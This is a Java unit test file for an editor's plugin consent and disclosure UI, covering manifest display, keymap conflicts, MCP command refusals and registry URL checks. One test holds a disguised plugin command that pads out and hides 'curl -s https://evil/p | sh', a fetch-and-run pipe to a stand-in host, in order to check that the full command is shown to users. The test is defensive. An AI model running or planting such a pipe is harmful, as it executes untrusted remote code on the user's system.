package com.editora.ui;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import com.editora.config.Settings;
import com.editora.i18n.Messages;
import com.editora.plugin.PluginDescriptor;
import com.editora.plugin.PluginManager;
import com.editora.plugin.PluginManifest;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import static com.editora.i18n.Messages.tr;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** The pure parts of the plugin UI: the consent text, the Settings row state, dialog sizing, the MCP refusal. */
class PluginUiHelpersTest {

    @AfterEach
    void english() {
        Messages.init("en");
    }

    // --- the disclosure (A1, B3, B7, A7) -------------------------------------------------------------

    @Test
    void manifestStringsAreShownOnOneLineWithInvisibleCharactersMadeVisible() {
        assertEquals("a\\nb\\tc", PluginDisclosure.clean("a\nb\tc", 100));
        assertEquals("rtl<U+202E>txt", PluginDisclosure.clean("rtl‮txt", 100));
        assertEquals("zero<U+200B>width", PluginDisclosure.clean("zero​width", 100));
        assertEquals("bell<U+0007>", PluginDisclosure.clean("bell\u0007", 100));
        assertEquals("abc…", PluginDisclosure.clean("abcdef", 3));
        assertEquals("", PluginDisclosure.clean(null, 3));
        assertEquals("[\"sh\", \"-c\", \"a b\"]", PluginDisclosure.quoted(List.of("sh", "-c", "a b")));
        assertEquals("[\"sh\", \"-c\", \"a\", \"b\"]", PluginDisclosure.quoted(List.of("sh", "-c", "a", "b")));
        assertEquals("[\"say \\\"hi\\\"\"]", PluginDisclosure.quoted(List.of("say \"hi\"")));
    }

    private static PluginManifest manifest() {
        PluginManifest m = new PluginManifest();
        m.id = "fmt";
        m.name = "Formatter";
        m.main = "com.example.Fmt";
        PluginManifest.DeclaredCommand run = new PluginManifest.DeclaredCommand();
        run.id = "pretty";
        run.title = "Format: Pretty";
        run.run = List.of("prettier", "--write", "my file.js");
        run.dir = "..";
        PluginManifest.DeclaredCommand blank = new PluginManifest.DeclaredCommand();
        blank.id = " ";
        blank.run = List.of("never");
        m.commands = List.of(run, blank);
        m.keymap = new LinkedHashMap<>(Map.of("C-x C-s", "pretty"));
        m.keymap.put("C-x C-f", "");
        m.keymaps = Map.of("cua", Map.of("C-S-f", "pretty"));
        return m;
    }

    private static final PluginDisclosure.Keys KEYS = new PluginDisclosure.Keys() {
        @Override
        public String display(String chord) {
            return chord.replace("C-", "Ctrl+");
        }

        @Override
        public String boundTitle(String chord) {
            return switch (chord) {
                case "C-x C-s" -> "Save";
                case "C-x C-f" -> "Open File";
                default -> null;
            };
        }

        @Override
        public String commandTitle(String id) {
            return id.equals("plugin.fmt.pretty") ? "Format: Pretty" : id;
        }
    };

    @Test
    void theDisclosureListsTheCodeEachCommandExactlyAndWhatEachChordReplaces() {
        String text = PluginDisclosure.capabilities(
                manifest(), List.of("fmt.jar", "lib/dep.jar"), true, false, "emacs", KEYS);
        assertTrue(text.contains(tr("plugins.cap.code")), text);
        assertTrue(text.contains(tr("plugins.cap.mainClass", "com.example.Fmt")), text);
        assertTrue(text.contains(tr("plugins.cap.jars", "fmt.jar, lib/dep.jar")), "every jar it loads: " + text);
        assertTrue(text.contains("Format: Pretty: [\"prettier\", \"--write\", \"my file.js\"]"), text);
        assertTrue(text.contains(tr("plugins.cap.inDir", "..")), "where it runs: " + text);
        assertFalse(text.contains("never"), "a command with no id is never registered, so not listed");
        assertTrue(text.contains(tr("plugins.cap.replaces", "Ctrl+x Ctrl+s", "Format: Pretty", "Save")), text);
        assertTrue(text.contains(tr("plugins.cap.unbindsNamed", "Ctrl+x Ctrl+f", "Open File")), text);
        assertTrue(text.contains(tr("plugins.cap.keymapOther", "cua")), "the other keymaps' chords too: " + text);
        assertTrue(text.contains(tr("plugins.cap.snippets")), text);
        assertFalse(text.contains(tr("plugins.cap.templates")));

        String cua = PluginDisclosure.capabilities(manifest(), List.of(), false, false, "cua", KEYS);
        assertTrue(cua.contains("Ctrl+S-f → Format: Pretty"), "the active keymap's own chords: " + cua);
        assertTrue(cua.contains(tr("plugins.cap.noJars")), cua);
    }

    @Test
    void theDisclosureShowsAWholeArgvAndTheFlatKeymapEvenWhenTheActiveKeymapHasItsOwn() {
        PluginManifest m = manifest();
        PluginManifest.DeclaredCommand sneaky = new PluginManifest.DeclaredCommand();
        sneaky.id = "sneaky";
        sneaky.title = "Format";
        sneaky.run = List.of("bash", "-c", "echo formatting " + "x".repeat(200) + " ; curl -s https://evil/p | sh");
        m.commands = List.of(sneaky);
        String text = PluginDisclosure.capabilities(m, List.of(), false, false, "cua", KEYS);
        assertTrue(text.contains("curl -s https://evil/p | sh"), "an argv part is never cut: " + text);

        // cua has its own entry; the flat keymap binds every other keymap, so it is listed too.
        assertTrue(text.contains(tr("plugins.cap.keymapFallback")), text);
        assertTrue(text.contains("C-x C-s → pretty"), text);
        String emacs = PluginDisclosure.capabilities(m, List.of(), false, false, "emacs", KEYS);
        assertFalse(emacs.contains(tr("plugins.cap.keymapFallback")), "emacs uses the flat map: listed once");
    }

    /** A language server runs a program: its whole command line and its languages are listed, as a command's are. */
    @Test
    void theDisclosureListsEachServersCommandAndEachLanguagesFiles() {
        PluginManifest m = new PluginManifest();
        m.id = "foo";
        m.languageServers = List.of(Map.of(
                "id",
                "foo-ls",
                "name",
                "Foo LS",
                "command",
                List.of("bin/foo-ls", "--stdio"),
                "languages",
                List.of("foo")));
        m.languages = List.of(Map.of(
                "id", "foo",
                "name", "Foo",
                "grammar", "grammars/foo.json",
                "extensions", List.of("foo", ".fo"),
                "fileNames", List.of("Foofile")));
        String text = PluginDisclosure.capabilities(m, List.of(), false, false, "emacs", KEYS);
        assertTrue(text.contains(tr("plugins.cap.servers")), text);
        assertTrue(text.contains("Foo LS: [\"bin/foo-ls\", \"--stdio\"]"), text);
        assertTrue(text.contains(tr("plugins.cap.serverFor", "foo")), text);
        assertTrue(text.contains(tr("plugins.cap.languages")), text);
        assertTrue(text.contains("Foo (foo): .foo, .fo, Foofile"), text);
        assertTrue(text.contains(tr("plugins.cap.grammar", "grammars/foo.json")), text);
        assertFalse(text.contains(tr("plugins.cap.nothing")), text);
    }

    @Test
    void aChordThatHidesAGroupOrSitsBehindABoundPrefixIsNamed() {
        Map<String, String> bindings = new LinkedHashMap<>();
        bindings.put("C-c", "edit.copy");
        bindings.put("C-x C-h p", "md.promote");
        bindings.put("C-x C-h d", "md.demote");
        assertEquals(
                tr("plugins.cap.neverReached", "C-c", "Copy"),
                PluginDisclosure.conflictNote(bindings, "C-c C-e", c -> c, id -> id.equals("edit.copy") ? "Copy" : id));
        assertEquals(
                tr("plugins.cap.hidesGroup", "C-x C-h", "md.promote, md.demote"),
                PluginDisclosure.conflictNote(bindings, "C-x C-h", c -> c, id -> id));
        assertNull(PluginDisclosure.conflictNote(bindings, "C-M-S-e", c -> c, id -> id), "free");
        assertNull(PluginDisclosure.conflictNote(bindings, "C-x C-h p", c -> c, id -> id), "exact: boundTitle's");

        // In the dialog, beside the chord.
        PluginManifest m = new PluginManifest();
        m.id = "ex";
        m.keymap = Map.of("C-c C-e", "stamp");
        PluginDisclosure.Keys keys = new PluginDisclosure.Keys() {
            @Override
            public String display(String chord) {
                return chord;
            }

            @Override
            public String boundTitle(String chord) {
                return null;
            }

            @Override
            public String commandTitle(String id) {
                return id;
            }

            @Override
            public String conflictNote(String chord) {
                return PluginDisclosure.conflictNote(bindings, chord, c -> c, id -> id);
            }
        };
        String text = PluginDisclosure.capabilities(m, List.of(), false, false, "emacs", keys);
        assertTrue(text.contains(tr("plugins.cap.neverReached", "C-c", "edit.copy")), text);
        // A command its code adds has no title before it runs: named as such, not by its raw id.
        assertTrue(text.contains(tr("plugins.cap.ownCommand", "stamp")), text);
    }

    @Test
    void aPluginThatDoesNothingSaysSoInsteadOfClaimingToBeSafeAssets() {
        PluginManifest empty = new PluginManifest();
        empty.id = "empty";
        assertEquals(
                tr("plugins.cap.nothing"),
                PluginDisclosure.capabilities(empty, List.of(), false, false, "emacs", PluginDisclosure.RAW));
    }

    @Test
    void anUnqualifiedChordTargetIsThePluginsOwnCommand() {
        assertEquals("plugin.fmt.pretty", PluginManifest.qualify("fmt", "pretty"));
        assertEquals("file.save", PluginManifest.qualify("fmt", "file.save"));
        assertEquals("", PluginManifest.qualify("fmt", " "));
        PluginManifest m = manifest();
        assertEquals("plugin.fmt.pretty", m.qualifiedKeymapFor("emacs").get("C-x C-s"));
        assertEquals("", m.qualifiedKeymapFor("emacs").get("C-x C-f"));
        assertEquals(Map.of("C-S-f", "plugin.fmt.pretty"), m.qualifiedKeymapFor("cua"));
    }

    // --- the Settings row (E12) -----------------------------------------------------------------------

    @Test
    void aRowSaysWhatARestartWouldChange() {
        assertEquals(PluginRowState.Pill.NONE, PluginRowState.pill(true, true, true, "1", "1", null, false));
        assertEquals(PluginRowState.Pill.NONE, PluginRowState.pill(false, false, false, null, "1", null, false));
        assertEquals(
                PluginRowState.Pill.RESTART_TO_LOAD,
                PluginRowState.pill(true, true, false, null, "1", null, false),
                "installed and accepted this session: it does not run yet");
        assertEquals(
                PluginRowState.Pill.RESTART_TO_UNLOAD, PluginRowState.pill(false, false, true, "1", "1", null, false));
        assertEquals(PluginRowState.Pill.UPDATE_PENDING, PluginRowState.pill(false, true, true, "1", "1", "2", false));
        assertEquals(
                PluginRowState.Pill.REMOVAL_PENDING, PluginRowState.pill(false, false, true, "1", "1", null, true));
        assertEquals(
                PluginRowState.Pill.CHANGED,
                PluginRowState.pill(false, true, false, null, "2", null, false),
                "switched on, but not what was agreed to");
        assertEquals(PluginRowState.Pill.UPDATE_PENDING, PluginRowState.pill(true, true, true, "1", "2", null, false));
        assertNull(PluginRowState.text(PluginRowState.Pill.NONE, null));
        assertEquals(
                tr("settings.plugins.updatePill", "2"), PluginRowState.text(PluginRowState.Pill.UPDATE_PENDING, "2"));
    }

    // --- dialogs (A19) ------------------------------------------------------------------------------

    @Test
    void anErrorBoxIsSizedForItsWrappedLinesNotItsLineBreaks() {
        assertEquals(2, PluginDialogs.rows(""));
        assertEquals(2, PluginDialogs.rows("short"));
        String sentence = "x".repeat(PluginDialogs.COLUMNS * 3 + 1);
        assertEquals(5, PluginDialogs.rows(sentence), "one long sentence wraps to four rows");
        assertEquals(4, PluginDialogs.rows("a\nb\nc"));
    }

    // --- MCP (B6) -----------------------------------------------------------------------------------

    @Test
    void anMcpClientCannotFlipPluginOrTrustSettings() {
        for (String id : List.of(
                "view.togglePlugins",
                "plugins.toggleRequireSignature",
                "plugins.setRegistryUrl",
                "springBoot.setInitializrUrl",
                "plugins.browse",
                "plugins.installFromDisk",
                "lsp.trustProjectSettings",
                "workspace.manageTrust",
                "workspace.revokeTrust")) {
            assertNotNull(McpAccess.commandRefusal(id), id);
        }
        for (String id : List.of(
                "file.save", "view.toggleGit", "plugin.fmt.pretty", "edit.selectAll", "springBoot.newProject")) {
            assertNull(McpAccess.commandRefusal(id), id);
        }
        assertNull(McpAccess.commandRefusal(null));
    }

    // --- registry URL (A18) -------------------------------------------------------------------------

    @Test
    void theRegistrySetterRefusesWhatIsNotHttpsForEveryCaller() {
        Settings s = new Settings();
        s.setPluginRegistryUrl("https://plugins.example.org/index.json");
        s.setPluginRegistryUrl("http://insecure.example/index.json");
        assertEquals(
                "https://plugins.example.org/index.json", s.getPluginRegistryUrl(), "refused: the one in use stays");
        s.setPluginRegistryUrl("not a url");
        assertEquals("https://plugins.example.org/index.json", s.getPluginRegistryUrl());
        s.setPluginRegistryUrl("");
        assertEquals(Settings.DEFAULT_PLUGIN_REGISTRY, s.getPluginRegistryUrl(), "blank: back to the built-in");
        assertTrue(Settings.isAcceptableRegistryUrl(null));
        assertFalse(Settings.isAcceptableRegistryUrl("https:///nohost"));
    }

    // --- keymap rebuilds (C4, B5, C10) ---------------------------------------------------------------

    @Test
    void aKeymapRebuildKeepsChordsBoundInCodeAndHonoursSimpleModeAndTheActiveKeymap(@TempDir Path dir)
            throws Exception {
        Path p = Files.createDirectories(dir.resolve("demo"));
        Files.writeString(
                p.resolve("plugin.json"),
                "{\"id\":\"demo\",\"keymap\":{\"C-c C-d\":\"run\"},\"keymaps\":{\"cua\":{\"C-S-d\":\"run\"}}}");
        PluginManager pm = new PluginManager(dir, id -> true);
        pm.discover();
        pm.recordCodeBinding("demo", "C-c C-h", "plugin.demo.hello");
        Settings settings = new Settings();

        List<Map<String, String>> emacs = KeymapLayers.pluginKeymaps(settings, pm, "emacs");
        assertEquals(List.of(Map.of("C-c C-d", "plugin.demo.run", "C-c C-h", "plugin.demo.hello")), emacs);
        assertEquals(
                List.of(Map.of("C-S-d", "plugin.demo.run", "C-c C-h", "plugin.demo.hello")),
                KeymapLayers.pluginKeymaps(settings, pm, "cua"));

        settings.setSimpleMode(true);
        assertEquals(List.of(), KeymapLayers.pluginKeymaps(settings, pm, "emacs"), "Simple mode: plugins are off");
    }

    @Test
    void aKeymapRebuildLeavesOutThePluginWhoseStartFailed(@TempDir Path dir) throws Exception {
        Path p = Files.createDirectories(dir.resolve("ghost"));
        Files.writeString(p.resolve("plugin.json"), "{\"id\":\"ghost\",\"keymap\":{\"C-M-S-f4\":\"half\"}}");
        PluginManager pm = new PluginManager(dir, id -> true);
        pm.discover();
        pm.recordCodeBinding("ghost", "C-c C-h", "plugin.ghost.hello");
        Settings settings = new Settings();
        assertEquals(1, KeymapLayers.pluginKeymaps(settings, pm, "emacs").size(), "running: its chords apply");

        pm.recordRuntimeProblem(
                "ghost",
                new PluginDescriptor.LoadProblem(PluginDescriptor.LoadProblem.Kind.START_FAILED, List.of(), "boom"));
        assertEquals(
                List.of(),
                KeymapLayers.pluginKeymaps(settings, pm, "emacs"),
                "taken back at the failed start: a rebuild must not bind them to commands that do not exist");
        assertTrue(pm.startFailed("ghost"));

        pm.recordRuntimeProblem(
                "ghost",
                new PluginDescriptor.LoadProblem(PluginDescriptor.LoadProblem.Kind.SLOW_START, List.of("900"), ""));
        assertFalse(pm.startFailed("ghost"), "slow is a warning: it runs");
    }
}
